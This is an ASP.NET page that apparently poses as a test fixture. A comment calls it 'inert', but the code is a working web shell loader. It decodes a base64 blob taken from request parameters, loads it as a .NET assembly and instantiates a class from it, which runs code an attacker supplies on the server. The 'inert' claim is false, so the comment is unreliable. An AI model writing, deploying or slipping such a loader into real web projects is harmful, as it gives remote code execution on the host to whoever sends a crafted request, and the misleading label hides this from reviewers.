<%@ Page Language="C#" %>
<%@ Import Namespace="System.Reflection" %>
<%
// Synthetic loader fixture: inert, reserved names only.
var tag = Request.Params["tok"].Length;
String body = Request.Params["blob"].Substring(tag);
byte[] raw = Convert.FromBase64String(body);
Assembly asm = Assembly.Load(raw);
asm.CreateInstance("Synthetic.Handler").GetHashCode();
%>
